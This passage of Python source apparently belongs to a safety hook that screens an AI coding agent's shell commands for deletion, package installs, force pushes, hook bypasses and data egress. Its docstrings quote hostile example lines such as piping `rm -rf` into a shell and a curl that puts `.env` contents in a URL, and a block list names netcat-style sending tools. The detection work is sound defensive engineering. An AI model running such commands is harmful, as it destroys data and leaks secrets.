    group: `| (sh)`, `| (cd /; sh)`), a here-string (`bash <<< "rm -rf x"`) or a process substitution (`sh <(…)`,
    `sh < <(…)`). `||` is no pipe. Every word of such a line counts as a command for every category."""
    parts = re.split(r"([;&|()`])", line.replace("&&", ";").replace("||", ";").replace("|&", "|"))
    piped = False
    # One entry per open `(`: whether a pipe feeds the group, so every command in it, up to its `)`, reads the pipe.
    groups = []
    for k in range(0, len(parts), 2):
        sep = parts[k - 1] if k else ""
        if sep == "|":
            piped = True
        elif sep == "(":
            groups.append(piped or bool(groups and groups[-1]))
        else:
            if sep == ")" and groups:
                groups.pop()
            piped = False
        words = [w for w in re.split(r"[ \t\n]+", parts[k]) if w]
        if not words:
            continue
        pos = exec_positions(words)
        substituted = parts[k].rstrip().endswith("<") and parts[k + 1:k + 2] == ["("]
        fed = piped or bool(groups and groups[-1])
        if any(RUN_SHELL.fullmatch(words[i].rsplit("/", 1)[-1]) for i in pos) and (
                fed or substituted or any(w.startswith("<<<") for w in words)):
            return True
        piped = False
    return False


def scan(line):
    """Word scanner: yields the REASONS key of each hit (install, push, noverify, destroy, tests, infra), or a
    (key, rule name) pair for the classes(), drops_data() and runs_download() hits, in order; the caller takes the
    first one the user has not quieted (loud()), so a quieted hit does not hide a later one.

    A package manager, `git` (for push) and a hook-bypass word count in command position, so a mention (`grep -rn "npm
    install" docs`, `make SKIP=lint`) passes; `--no-verify`, `HUSKY=0`, `LEFTHOOK=0` and `SKIP=` count anywhere in a
    line that runs git or a hook runner (HOOK_RUNNERS). In a line that may run text as code (feeds()) every word
    counts for an install, a push and a hook bypass, as before: `echo "pnpm add zod" | sh` asks. In a line that pipes
    or here-strings text into a shell (shell_fed()) every word counts for every category: `echo "rm -rf x" | sh`."""
    segs = []
    fed = shell_fed(line)
    for seg in re.split(r"[;&|()`]", line):
        words = [w for w in re.split(r"[ \t\n]+", seg) if w]
        first = starts(words)
        segs.append((words, first, exec_positions(words, first)))  # once per segment: every check reads these
    names = {words[i].rsplit("/", 1)[-1] for words, _, pos in segs for i in pos}
    loose = feeds(names) or ("git" in names and any(git_runs(words, pos) for words, _, pos in segs))
    hooked = bool(names & HOOK_RUNNERS)
    if re.search(r"(^|/|[^\w-])rm\b", line) and removes_line(line, fed):
        yield "destroy"
    for words, first, pos in segs:
        pm = sub = upd = git = push = force = skip = False
        pmops = 0  # operands after the package manager word, past option values
        bypassed = False
        at = set(pos)
        ran = at - set(first)  # a command a runner runs (`npm exec -- rm`) is no install alias
        # The positions the per-category checks read: with text fed to a shell, every word that is not an option.
        cmd = sorted(at | {i for i, w in enumerate(words) if not w.startswith("-")}) if fed else pos
        if destroys(words, cmd):
            yield "destroy"
        rule = installs(words, cmd)
        if rule:
            yield "install", rule
        if drops_tests(words, cmd):
            yield "tests"
        if infra(words, cmd):
            yield "infra"
        hit = classes(words, cmd)
        if hit:
            yield hit
        hookspath = False
        for i, x in enumerate(words):
            bypass = re.fullmatch(r"--no-veri(f|fy)?", x) or x in ("HUSKY=0", "LEFTHOOK=0") or x.startswith("SKIP=")
            if (bypass and (i in at or loose or hooked)) or re.search(r"core\.hookspath=", x.lower()):
                bypassed = True
            elif re.search(r"core\.hookspath$", x.lower()):  # `git config core.hooksPath x`: it outlives the command
                hookspath = True
            if re.search(r"(^|/)git$", x) and (i in at or loose):
                git = True
            if skip:
                skip = False
                continue
            if pm and x in PM_VALUE:
                skip = True
                continue
            if sub and (not x.startswith("-") or x == "--latest"):
                sub = False
                yield "install"
            # A word right after `run`, `exec` or `dlx` names a script or binary (`npm run up`), unless that
            # word follows a flag and may be its value (`yarn --cwd exec add zod`).
            if pm and x in INSTALL and i not in ran and not (
                    i > 1 and words[i - 1] in ("run", "exec", "dlx") and not words[i - 2].startswith("-")):
                # A bare update counts only as the manager's first operand (`npm run migrate up` runs a script), and
                # `bun upgrade` updates bun itself.
                sub, upd = True, x in PM_UPDATE and not pmops and not (pm == "bun" and x == "upgrade")
            if pm and not x.startswith("-"):
                pmops += 1
            if re.search(r"(^|/)(npm|pnpm|yarn|bun)$", x) and (i in at or loose):
                pm, pmops = x.rsplit("/", 1)[-1], 0
            if git and re.match(r"remote\.[^=]*\.push=\+", x.lower()):
                force = True
            if git and x == "push" and (i == 0 or words[i - 1] != "stash"):
                push = True
            elif push and (x in ("--force", "--mirror") or re.fullmatch(r"-[a-zA-Z]*f[a-zA-Z]*", x) or x.startswith("+")):
                force = True
        if hookspath:  # a written hooks path skips every later hook: no SOFT rule
            yield "noverify", "hookspath"
        if bypassed:  # a push that skips its pre-push hook leaves the machine: no SOFT rule
            yield "noverify", "noverify-push" if push else "noverify"
        if sub and upd:  # `pnpm up`, `npm update --save`: no package followed, so every dependency moves
            yield "install", "install-update"
        if any(sub == "commit" and any(re.fullmatch(r"-[a-zA-Z]*n[a-zA-Z]*", x) for x in rest)
               for sub, rest in git_subs(words, None if loose else at)):
            yield "noverify"
        if force:
            yield "push"
        # Also after a force hit, so quieting `push` leaves the default-branch push asking.
        if push and any(sub == "push" and pushes_default(rest, dirs)
                        for sub, rest, dirs in git_subs(words, None if loose else at, where=True)):
            yield "pushdefault", "push-default"
    # Whole-line classes last, so a command the per-segment checks know keeps its own reason.
    if drops_data(line):
        yield "data", "sql-drop"
    if flushes_redis(line):
        yield "data", "redis-flush"
    if gh_mutates(line):
        yield "publish", "gh-api-graphql"
    if runs_download(line):
        yield "remote-code", "curl-pipe-shell"


def agent(raw):
    """The name of this plugin's agent the call runs in (`agent_type` is `developer-os:<name>`), None in the main
    session (no agent_type) or another plugin's agent."""
    m = re.search(r'"agent_type"\s*:\s*"developer-os:([^"]*)"', raw)
    return m.group(1) if m else None


def read_only(raw):
    """True inside one of this plugin's read-only agents."""
    return agent(raw) in READ_ONLY


# A documentation file by its extension, or anything under a `docs/` or `doc/` directory of the project.
DOC_PATH = re.compile(r"\.(md|mdx|markdown|rst|adoc|asciidoc)$|(^|/)docs?/", re.I)
# Test support next to TEST_PATH: e2e suites, fixtures, mocks, snapshots, pytest's conftest.py.
QA_PATH = re.compile(r"(^|/)(e2e|cypress|specs?|fixtures|__fixtures__|__mocks__|__snapshots__)/|(^|/)conftest\.py$|\.snap$")
INSTRUCTIONS = {"claude.md", "agents.md"}


def out_of_scope(name, cwd, path):
    """True when a WRITERS agent edits a path outside its role: docs-writer anything but DOC_PATH, or CLAUDE.md or
    AGENTS.md; qa-expert anything but TEST_PATH or QA_PATH; implementer CLAUDE.md or AGENTS.md (its worktree is
    other_worktree()'s to guard). The path is matched relative to the project root
    (toplevel(cwd)), so a parent directory named `docs` or `tests` above the project does not count; a path in a
    temp directory passes."""
    if name not in WRITERS:
        return False
    where = target(cwd if isinstance(cwd, str) and os.path.isabs(cwd) else os.getcwd(), path)
    # Resolved, so a temp link into the project is no temp path; macOS resolves `/var/folders` to `/private/var/folders`.
    if scratch(where) or where.startswith("/private/var/folders/"):
        return False
    root = toplevel(cwd)
    rel = where[len(root) + 1:] if root and where.startswith(root + os.sep) else where
    if name == "implementer":
        return os.path.basename(rel).lower() in INSTRUCTIONS
    if name == "docs-writer":
        return os.path.basename(rel).lower() in INSTRUCTIONS or not DOC_PATH.search(rel)
    return not (TEST_PATH.search(rel) or QA_PATH.search(rel))


def git_writes(sub, rest):
    """A git subcommand that changes the tree, the index, refs or config; listing forms pass."""
    if sub == "apply" and "--apply" not in rest and any(x in ("--check", "--stat", "--numstat", "--summary") for x in rest):
        return False
    if sub in GIT_WRITE:
        return True
    args = [x for x in rest if not x.startswith("-")]
    if sub == "fetch":  # a refspec after the remote that writes outside refs/remotes moves a local ref (`main:main`)
        args = [x for k, x in enumerate(rest) if not x.startswith("-") and (k == 0 or rest[k - 1] not in FETCH_VALUE)]
        dsts = [x.split(":", 1)[1] for x in args[1:] if ":" in x and "://" not in x]
        return any(d and not d.startswith("refs/remotes/") for d in dsts)
    if sub == "stash":
        return rest[:1] not in (["list"], ["show"])
    if sub == "submodule":
        return args[:1] not in ([], ["status"], ["summary"])
    if sub == "bisect":
        return args[:1] not in (["log"], ["visualize"], ["view"])
    if sub in ("diff", "log", "show", "format-patch", "archive"):  # an output file or directory outside scratch
        outs = []
        for k, x in enumerate(rest):
            name, eq, value = x.partition("=")
            if long(name, "--output") or long(name, "--output-directory") or (x.startswith("-o") and not x.startswith("--")):
                if not eq:
                    value = x[2:] if x.startswith("-o") and len(x) > 2 else (rest[k + 1] if k + 1 < len(rest) else "")
                outs.append(value or ".")
        # format-patch without an output directory writes one file per commit into the current directory.
        if sub == "format-patch" and not outs and "--stdout" not in rest:
            return True
        if not all(scratch(o) for o in outs):
            return True
    if sub == "worktree":
        return rest[:1] in (["add"], ["remove"], ["move"], ["prune"], ["repair"])
    if sub == "remote":
        return rest[:1] in (["add"], ["remove"], ["rm"], ["rename"], ["set-url"], ["set-head"], ["set-branches"], ["prune"])
    if sub == "notes":
        return rest[:1] not in ([], ["list"], ["show"])
    if sub in ("branch", "tag"):
        changes = {"-d", "-D", "-m", "-M", "-c", "-C", "-f", "-a", "-s", "--delete", "--move", "--copy", "--force"}
        lists = {"-l", "--list", "-a", "-r", "--all", "--remotes", "--contains", "--no-contains", "--merged",
                 "--no-merged", "--points-at", "-n", "-v", "-vv", "--show-current", "--sort"}
        flags = [x.split("=")[0] for x in rest if x.startswith("-")]
        return any(f in changes for f in flags if not (sub == "branch" and f == "-a")) or (
            bool(args) and not any(f in lists for f in flags))
    if sub == "config":
        reads = ("--get", "--get-all", "--get-regexp", "--list", "-l", "--show-origin")
        edits = ("--unset", "--unset-all", "--add", "--replace-all", "--rename-section", "--remove-section", "--edit", "-e")
        return not any(x in reads for x in rest) and (len(args) >= 2 or any(x in edits for x in rest))
    return False


def unquoted(cmd):
    """The command, JSON-unescaped, with each single-quoted string replaced by `q`, `<` and `>` blanked in
    each double-quoted one unless it follows `-c` or `eval`, and then quotes, `$` and braces dropped.
    Backslashes are tracked as the shell does. None when the quotes do not balance, when a double-quoted
    string holds `$(...)` or a backtick (its own quotes nest), or when text may be fed to a shell (`<<<`,
    `| sh`): the caller then checks every view."""
    try:
        s = json.loads('"%s"' % cmd)
    except ValueError:
        return None
    if re.search(r"<<<|\|\s*(\S*/)?(ba|z|da|k)?sh(\s|$)", s):
        return None
    # `before` would be every character so far, rebuilt per quote (quadratic); keep a 64-character tail for
    # the `eval`/`-c` test and a flag for a shell word, fed from the text added since the last quote.
    # ponytail: a word longer than 64 characters (a long `-c` cluster or path) is cut; lengthen if it matters.
    out, i, tail, frag, shell, last = [], 0, "", "", False, 0
    while i < len(s):
        c = s[i]
        if c == "\\":
            out.append(s[i:i + 2])
            i += 2
            continue
        if c == "'":
            j = s.find("'", i + 1)
            if j < 0:
                return None
            out.append("q")
            i = j + 1
            continue
        if c == '"':
            j = i + 1
            while j < len(s) and s[j] != '"':
                j += 2 if s[j] == "\\" else 1
            if j >= len(s):
                return None
            body = s[i + 1:j]
            if "$(" in body or "`" in body:
                return None
            # The shell runs the text after its own `-c` (not `python3 -c`) or after `eval`.
            new = "".join(out[last:])
            tail = (tail + re.sub(r"\s+", " ", new))[-64:]
            words = re.split(r"[\s;&|()`]+", frag + new)
            shell = shell or any(re.search(SHELL, w) for w in words)
            run = re.search(r"(^|\s)eval\s*$", tail) or (re.search(r"(^|\s)-[a-zA-Z]*c\s*$", tail) and shell)
            out.append(body if run else re.sub(r"[<>]", " ", body))
            frag, last = words[-1][-64:], len(out) - 1
            i = j + 1
            continue
        out.append(c)
        i += 1
    return re.sub(r"[\"\\${}]", "", "".join(out))


# `-m "$(cat <<'EOF'` or `<<"EOF"`, up to the end of the delimiter line.
HEREDOC = re.compile(r"""(\s(?:-[a-zA-Z]*m|--message)(?:=|\s+))"\$\(\s*cat\s+<<(-?)\s*(['"])(\w+)\3[ \t]*\n""")


def in_commit(s, at):
    """The command that holds position `at` is `git commit`: from the last command break before `at`, past leading
    `NAME=value` words, a `git` word, its global options, then `commit`. A quoted `;` before `at` cuts the command
    short and reads as no commit, so the value stays scanned."""
    words = re.split(r"[;&|()\n]", s[:at])[-1].split()
    k = 0
    while k < len(words) and re.fullmatch(r"[A-Za-z_]\w*=.*", words[k]):
        k += 1
    if k >= len(words) or not re.search(r"(^|/)git$", words[k]):
        return False
    k += 1
    while k < len(words) and words[k].startswith("-"):
        k += 2 if words[k] in TEXT_GLOBAL else 1
    return k < len(words) and words[k] == "commit"


def heredocs(s):
    """`git commit -m "$(cat <<'EOF' ... EOF\\n)"` becomes `-m x`: a quoted-delimiter heredoc is never expanded. The
    body ends at the first line that is the delimiter (`<<-` strips leading tabs), and only `)"` may follow it;
    anything else after that line is a command the shell runs, so the value stays. Only the `-m` of `git commit`
    (in_commit()): the same option of another command (`python3 -m`) is scanned."""
    pos = 0
    while True:
        m = HEREDOC.search(s, pos)
        if not m:
            return s
        if not in_commit(s, m.start()):
            pos = m.end()
            continue
        lines, end = s[m.end():].split("\n"), None
        for k, line in enumerate(lines):
            if (line.lstrip("\t") if m.group(2) else line) == m.group(4):
                rest = "\n".join(lines[k + 1:])
                end = re.match(r'\s*\)"', rest)
                break
        if not end:
            pos = m.end()
            continue
        s = s[:m.start()] + m.group(1) + "x" + rest[end.end():]
        pos = m.start() + len(m.group(1)) + 1


def runs(quoted):
    """A quoted value the shell expands into commands: double quotes holding `$(` or a backtick."""
    return quoted[0] == '"' and ("$(" in quoted or "`" in quoted)


# A shell word: unquoted characters and quoted strings, after spaces, tabs or a backslash-newline; a bare newline or
# an operator ends the command.
WORD = re.compile(r"""(?:[ \t]|\\\n)+((?:[^\s;&|()<>"'`\\]+|\\[^\n]|"(?:[^"\\]|\\.)*"|'[^']*')+)""")
QUOTED = re.compile(r""""(?:[^"\\]|\\.)*"|'[^']*'""")
# (command, its subcommands whose option values are text, those options).
TEXT_OPTIONS = {"git": ({"commit", "tag", "stash", "merge", "log", "notes"},
                        re.compile(r"-[a-zA-Z]*m|-F|--message|--file|--grep")),
                "gh": ({"pr", "issue", "release"}, re.compile(r"-[tbn]|--title|--body|--notes"))}
TEXT_GLOBAL = {"-C", "-c", "--git-dir", "--work-tree", "--namespace", "-R", "--repo"}


def texts(s):
    """Each quoted value of a text option becomes `x`: `-m`, `-F`, `--message`, `--file` or `--grep` of `git commit`,
    `tag`, `stash`, `merge`, `log` or `notes`, and `--title`, `--body` or `--notes` (`-t`, `-b`, `-n`) of `gh pr`,
    `issue` or `release`; also as `--body="..."`. A double-quoted value that runs commands stays (runs())."""
    cuts, last = [], 0
    for m in re.finditer(r"(?:^|(?<=[\s;&|(]))(?:[^\s;&|()<>\"'`]*/)?(git|gh)(?=\s)", s):
        if m.start() < last:
            continue
        subs, flag = TEXT_OPTIONS[m.group(1)]
        words, p = [], m.end()
        while True:
            w = WORD.match(s, p)
            if not w:
                break
            words.append((w.start(1), w.end(1)))
            p = w.end()
        last = p
        toks = [s[a:b] for a, b in words]
        k = 0
        while k < len(toks) and toks[k].startswith("-"):
            k += 2 if toks[k] in TEXT_GLOBAL else 1
        if k >= len(toks) or toks[k] not in subs:
            continue
        for j in range(k + 1, len(toks)):
            a, b = words[j]
            eq = re.fullmatch(r"(--[\w-]+=)(.*)", toks[j], re.S)
            if eq and flag.fullmatch(eq.group(1)[:-1]) and QUOTED.fullmatch(eq.group(2)) and not runs(eq.group(2)):
                cuts.append((a + len(eq.group(1)), b))
            elif flag.fullmatch(toks[j - 1]) and QUOTED.fullmatch(toks[j]) and not runs(toks[j]):
                cuts.append((a, b))
    for a, b in reversed(cuts):
        s = s[:a] + "x" + s[b:]
    return s


# Commands that never run the text they read or are given: a quoted-delimiter heredoc into them is data. `gh` counts
# only without `api` in its command.
INERT = {"cat", "tee", "git", "gh", "echo", "printf", "cd", "mkdir", "ls", "pwd", "true", "wc", "head", "tail", "grep",
         "rg", "sort", "diff"}
HEREDOC_OP = re.compile(r"<<(-?)[ \t]*(?:'(\w+)'|\"(\w+)\"|\\?(\w+))")


def bodies(s):
    """The body of each quoted-delimiter heredoc (`<<'EOF'`, `<<"EOF"`, `<<-'EOF'`) removed, when every heredoc in
    the command has a quoted delimiter and every command in it (outside the bodies) is INERT: the shell never
    expands such a body and these commands do not run it, so `gh pr create --body "$(cat <<'EOF' ...)"` and `cat >
    notes.md <<'EOF'` are not scanned as commands, while `bash <<'EOF'`, `psql <<'EOF'` and `cat <<'EOF' | sh` are.
    The quotes, `$(...)` nesting and comments are tracked; a backtick, `$'...'`, an unbalanced `)` or an
    unterminated body leaves the command unchanged."""
    if "<<" not in s:
        return s
    cuts, pending, stack, i, n = [], [], [], 0, len(s)
    while i < n:
        c, ctx = s[i], (stack[-1] if stack else None)
        if ctx == "'":
            if c == "'":
                stack.pop()
            i += 1
            continue
        if c == "`" or (ctx != '"' and s.startswith("$'", i)):
            return s
        if c == "\\":
            i += 2
            continue
        if ctx == '"':
            if c == '"':
                stack.pop()
            elif s.startswith("$(", i):
                stack.append("(")
                i += 1
            i += 1
            continue
        if s.startswith("((", i) or s.startswith("$[", i):  # arithmetic: `<<` there is a shift
            return s
        if c in "'\"(":
            stack.append(c)
        elif c == ")":
            if ctx != "(" or pending:  # a `$(...)` that closes before its heredoc body: the body runs as commands
                return s
            stack.pop()
        elif c == "#" and (i == 0 or s[i - 1] in " \t\n;&|()<>"):
            e = s.find("\n", i)
            i = n if e < 0 else e
            continue
        elif s.startswith("<<<", i):
            i += 3
            continue
        elif s.startswith("<<", i):
            m = HEREDOC_OP.match(s, i)
            if not m or m.group(4):  # an unquoted delimiter: the body is expanded, so it stays
                return s
            pending.append((m.group(1), m.group(2) or m.group(3)))
            i = m.end()
            continue
        elif c == "\n" and pending:
            i += 1
            for tabs, delim in pending:
                j = i
                while True:
                    e = s.find("\n", j)
                    e = n if e < 0 else e
                    if (s[j:e].lstrip("\t") if tabs else s[j:e]) == delim:
                        break
                    if e >= n:
                        return s
                    j = e + 1
                cuts.append((i, e))  # the body and the delimiter line; the newline after it stays
                i = e + 1
            pending = []
            continue
        i += 1
    if pending or stack or not cuts:
        return s
    t = s
    for a, b in reversed(cuts):
        t = t[:a] + t[b:]
    e = json.dumps(t, ensure_ascii=False)[1:-1]
    for v in (view(e, ";"), view(e, ";", True)):
        for seg in re.split(r"[;&|()`]", v):
            words = [w for w in re.split(r"[ \t\n]+", seg) if w]
            for k in exec_positions(words):
                name = words[k].rsplit("/", 1)[-1]
                if not re.fullmatch(r"[A-Za-z_]\w*=.*|#.*", name) and (name not in INERT or not builtin(name, words[k + 1:])):
                    return s
    return t


# git and gh subcommands that read a heredoc as data; an alias (`git -c alias.x='!sh' x`, a `gh` alias) may run it.
GIT_INERT = {"commit", "tag", "notes", "stash", "merge", "log", "show", "diff", "status", "add", "push", "fetch",
             "hash-object", "apply", "am", "branch", "switch", "checkout", "rev-parse"}


def builtin(name, rest):
    """For `git` and `gh`, a built-in subcommand that does not run text (GIT_INERT; `gh pr`, `issue`, `release`), past
    global options; `git -c` or `--config-env` can define an alias, so it counts as no built-in. True for the rest."""
    if name not in ("git", "gh"):
        return True
    j = 0
    while j < len(rest) and rest[j].startswith("-"):
        if rest[j] in ("-c", "--config-env") or rest[j].startswith("--config-env="):
            return False
        j += 2 if rest[j] in TEXT_GLOBAL else 1
    sub = rest[j] if j < len(rest) else ""
    return sub in GIT_INERT if name == "git" else sub in ("pr", "issue", "release")


def messages(cmd):
    """The command with the text the shell never runs taken out, so its words are not scanned as commands: the text
    options of git and gh commands (texts(): `git commit -m "..."` among them), `git commit -m "$(cat <<'EOF' ...
    )"` (heredocs()), and the bodies of quoted-delimiter heredocs into INERT commands (bodies()). Each is scoped to
    its own command, so `-m "pip"` of `python3` stays. A double-quoted value holding `$(` or a backtick stays, since
    the shell runs that. The command stays JSON-escaped."""
    try:
        s = json.loads('"%s"' % cmd)
    except ValueError:
        return cmd
    t = heredocs(s) if "commit" in s else s
    t = bodies(texts(t))
    return cmd if t == s else json.dumps(t, ensure_ascii=False)[1:-1]


def joined(cmd):
    """The command with each newline inside single or double quotes turned into a space, the others kept, so a
    view that reads a newline as `;` keeps `git -c x.y="a\\nb" push -f` one command; backslashes are tracked as the
    shell does. The command stays JSON-escaped; unchanged when it holds no quoted newline or does not parse."""
    try:
        s = json.loads('"%s"' % cmd)
    except ValueError:
        return cmd
    out, quote, i = [], None, 0
    while i < len(s):
        c = s[i]
        if c == "\\" and quote != "'":
            out.append(s[i:i + 2])
            i += 2
            continue
        if quote and c == "\n":
            c = " "
        elif c == quote:
            quote = None
        elif not quote and c in "'\"":
            quote = c
        out.append(c)
        i += 1
    return json.dumps("".join(out), ensure_ascii=False)[1:-1]


def scratch(path):
    """/dev/null, a standard stream, or a path inside a temp directory, after normalizing."""
    t = os.path.normpath(path)
    return t in ("/dev/null", "/dev/stdout", "/dev/stderr") or t.startswith("/dev/fd/") or (t + "/").startswith(TEMP)


def redirects(line):
    """A redirect (`>`, `>>`, `>|`, `&>`, `>&file`) into a file that is not scratch. `=>` and `->` are not
    redirects."""
    for m in re.finditer(r"(?<![<=-])>[>|]?\s*(&?)([^\s;&|()<>]*)", line):
        target = m.group(2)
        if not target or (m.group(1) and (target.isdigit() or target == "-")):
            continue
        if not scratch(target):
            return True
    return False


def writes(line):
    """A write-shaped command in any segment: a file-changing binary that writes outside scratch or
    `sed -i`/`perl -i` in command position, a git subcommand that changes state, `gh pr checkout`, or a
    formatter or test run that rewrites files (FIX_FLAGS; `-u`/`--update` next to a test runner); the
    commands in command position or run by a runner (exec_positions)."""
    for seg in re.split(r"[;&|()`]", line):
        words = [w for w in re.split(r"[ \t\n]+", seg) if w]
        pos = exec_positions(words)
        if rewrites(words, pos):
            return True
        for i in pos:
            x = words[i]
            name = x.rsplit("/", 1)[-1]
            if name in WRITE_BIN:
                args = [w for w in words[i + 1:] if not w.startswith("-")]
                if name == "dd":
                    args = [w[3:] for w in args if w.startswith("of=")]
                elif name in ("chmod", "chown", "chgrp"):
                    args = args[1:]  # the first operand is the mode or owner
                elif name == "patch":
                    args = []  # it writes the files its diff names, not its arguments
                elif name in ("cp", "mv", "install", "ln"):
                    # `-t dir` names the destination before the sources: ask rather than parse it.
                    if any(w.startswith("--target-directory") or short(w, "t") for w in words[i + 1:]):
                        return True
                    args = args[-1:]
                if not args or not all(scratch(a) for a in args):
                    return True
            if name in ("sed", "perl") and any(
                    w == "--in-place" or w.startswith("--in-place=") or re.match(r"-(?![MmI])[a-zA-Z]*i", w)
                    for w in words[i + 1:]):  # perl's -M/-m/-I take a module or path (`-MList::Util`)
                return True
    return False


def rewrites(words, pos, allowed=frozenset()):
    """In one segment: a formatter or test run that rewrites files (FIX_FLAGS; `-u`/`--update` next to a test
    runner), `gh pr checkout`, or a git subcommand that changes state (git_writes), at a command position in pos.
    A git subcommand in allowed passes, except one that stages the whole tree (whole_tree())."""
    if any(w.split("=")[0] in FIX_FLAGS for w in words) or (
            {"-u", "--update"} & set(words) and TEST_RUNNERS & {w.rsplit("/", 1)[-1] for w in words}):
        return True
    if any(words[i].rsplit("/", 1)[-1] == "gh" and words[i + 1:i + 3] == ["pr", "checkout"] for i in pos):
        return True
    return any(git_writes(sub, rest) and not (sub in allowed and not whole_tree(sub, rest))
               for sub, rest in git_subs(words, pos))


def whole_tree(sub, rest):
    """`git add` of the whole tree (ADD_ALL), or `git commit -a`/`--all` (also in a cluster such as `-am`)."""
    if sub == "add":
        return bool(ADD_ALL & set(rest))
    return sub == "commit" and any(w == "--all" or re.fullmatch(r"-[A-Za-z]*a[A-Za-z]*", w) for w in rest)


def writer_git(line, name=None):
    """rewrites() in any segment: what the WRITERS agent name asks for, past its WRITER_GIT. Its own redirects and
    file writes pass."""
    allowed = WRITER_GIT.get(name, frozenset())
    for seg in re.split(r"[;&|()`]", line):
        words = [w for w in re.split(r"[ \t\n]+", seg) if w]
        if rewrites(words, exec_positions(words), allowed):
            return True
    return False


# `gh` subcommands that only read: the second word (`gh pr view`), or the first for a top-level one (`gh search`).
GH_READS = {"view", "list", "ls", "diff", "status", "checks", "watch"}
GH_TOP_READS = {"status", "search", "help", "version"}
# Commands that send to another host whatever they are given.
NET_SEND = {"nc", "ncat", "netcat", "socat", "telnet", "ftp", "scp", "sftp", "rsync", "ssh", "mail", "mailx", "sendmail",
            "dig", "nslookup", "host"}
# A shell expansion in a command's words: `$(...)`, a backtick, `${...}` or `$NAME`.
EXPANDS = re.compile(r"\$\(|`|\$\{|\$[A-Za-z_]")
# curl long options that send a body, a form, an upload or a file's content (`--data-binary`, `--form-string`).
CURL_SEND = ("--data", "--json", "--form", "--upload-file", "--config", "--url-query", "--variable")
# curl long options that write a file: outside scratch, a download into the tree.
CURL_OUT = {"--output", "--dump-header", "--cookie-jar", "--trace", "--trace-ascii", "--stderr", "--output-dir",
            "--libcurl"}
# curl short options that take a value (the rest of the cluster, or the next word).
CURL_VALUE = set("AbcCdDeEFHKmoPQrtTuUwxXYyz")
# wget short options that take a value.
WGET_VALUE = set("OoaPietTwQUBlARDXI")


def curl_sends(rest):
    """(REASONS key, rule) for a curl with these words: a body, form, upload, config or file header ("egress"), a
    method other than GET or HEAD ("egress"), or an output file outside scratch or `-O` ("readonly"); else None."""
    out = lambda v: v != "-" and not scratch(v)
    k = 0
    while k < len(rest) and rest[k] != "--":
        x, nxt = rest[k], rest[k + 1] if k + 1 < len(rest) else ""
        k += 1
        if x.startswith("--"):
            name, eq, value = x.partition("=")
            value = value if eq else nxt
            if name.startswith(CURL_SEND) or (name == "--request" and value.upper() not in ("GET", "HEAD")) or (
                    name == "--header" and value.startswith("@")):
                return "egress", "curl-send"
            if name.startswith("--remote-name") or (name in CURL_OUT and out(value)):
                return "readonly", "curl-output"
            continue
        if not x.startswith("-"):
            continue
        for j, c in enumerate(x[1:], 1):
            if c == "O":
                return "readonly", "curl-output"
            if c not in CURL_VALUE:
                continue
            value = x[j + 1:] or nxt
            k += 0 if x[j + 1:] else 1
            if c in "dFTK" or (c == "X" and value.upper() not in ("GET", "HEAD")) or (c == "H" and value.startswith("@")):
                return "egress", "curl-send"
            if c in "oDc" and out(value):
                return "readonly", "curl-output"
            break
    return None


def wget_sends(rest):
    """(REASONS key, rule) for a wget with these words: a body, method, URL list or wgetrc command ("egress"), or a
    download or log into the tree ("readonly"): each `-O`/`-P` and `-o`/`-a` into scratch (`-O -` is stdout), and
    without `-O` or `-P` only `--spider`, which saves nothing."""
    docs, logs = [], []
    for k, x in enumerate(rest):
        nxt = rest[k + 1] if k + 1 < len(rest) else ""
        if x.startswith("--"):
            name, eq, value = x.partition("=")
            value = value if eq else nxt
            if name.startswith(("--post-", "--body-", "--method", "--input-file", "--execute", "--config")):
                return "egress", "wget-send"
            if name in ("--output-document", "--directory-prefix"):
                docs.append(value)
            elif name in ("--output-file", "--append-output"):
                logs.append(value)
            continue
        if not x.startswith("-"):
            continue
        for j, c in enumerate(x[1:], 1):
            if c not in WGET_VALUE:
                continue
            value = x[j + 1:] or nxt
            if c in "ie":
                return "egress", "wget-send"
            (docs if c in "OP" else logs if c in "oa" else []).append(value)
            break
    saved = docs or ([] if "--spider" in rest else ["."])
    if all(p == "-" or scratch(p) for p in saved + logs):
        return None
    return "readonly", "wget-output"


def gh_sends(rest, line):
    """The rule when `gh` (rest: its words) acts on GitHub, None for a read: a subcommand other than GH_READS (or
    GH_TOP_READS, `auth status`, `--help`), a `gh api` request other than GET or with `--input`, or `gh api graphql`
    whose line holds `mutation` or reads a field from a file (`-F query=@q.graphql`)."""
    # Help only as a flag of its own: after an option (`-t -h`, `-d --help`) it is that option's value.
    if any(x in ("--help", "-h") and (k == 0 or not rest[k - 1].startswith("-")) for k, x in enumerate(rest)):
        return None
    ops = [x for k, x in enumerate(rest) if not x.startswith("-") and (k == 0 or rest[k - 1] not in CLI_VALUE["gh"])]
    if not ops or ops[0] in GH_TOP_READS or ops[:2] == ["auth", "status"]:
        return None
    if ops[0] == "api":
        method, endpoint = gh_request(rest)
        if endpoint == "graphql":
            files = any("=@" in x for x in rest) or any(x.split("=")[0] == "--input" for x in rest)
            return "gh-api-graphql" if files or re.search(r"mutation", line, re.I) else None
        if method != "GET" or any(x.split("=")[0] == "--input" for x in rest):
            return "gh-api-send"
        return None
    return None if ops[1:2] and ops[1] in GH_READS else "gh-write"


def egress(line):
    """(REASONS key, rule) when a command in command position, or run by a runner, sends data off this machine or
    acts on GitHub: gh_sends(), curl_sends(), wget_sends(), a NET_SEND command, `git send-email`, or a curl or wget
    URL that leaks() (a secret, a long query, a base64 or hex run); None otherwise. For the READ_ONLY agents."""
    for seg in re.split(r"[;&|()`]", line):
        words = [w for w in re.split(r"[ \t\n]+", seg) if w]
        pos = exec_positions(words)
        for i in pos:
            name, rest = words[i].rsplit("/", 1)[-1], words[i + 1:]
            hit = None
            if name == "gh":
                rule = gh_sends(rest, line)
                hit = ("egress", rule) if rule else None
            elif name in FETCHERS:
                hit = (curl_sends if name == "curl" else wget_sends)(rest) or (
                    ("egress", "url-leak") if any(leaks(w) for w in rest if not w.startswith("-"))
                    or any(leaks(u) for u in LINE_URL.findall(line)) else None)
            elif name in NET_SEND or (name == "openssl" and "s_client" in rest):
                hit = "egress", "net-send"
            if hit:
                return hit
        if any(sub == "send-email" for sub, _ in git_subs(words, pos)):
            return "egress", "git-send-email"
    return None


def fetches(line):
    """curl or wget in command position, or run by a runner, in any segment of a view."""
    for seg in re.split(r"[;&|()`]", line):
        words = [w for w in re.split(r"[ \t\n]+", seg) if w]
        if any(words[i].rsplit("/", 1)[-1] in FETCHERS for i in exec_positions(words)):
            return True
    return False


def fetch_expands(cmd):
    """A curl or wget word in the command, JSON-unescaped, followed before the next command break by a shell
    expansion (EXPANDS): the URL or a header is built when the command runs (`curl https://x/$(cat .env)`), so
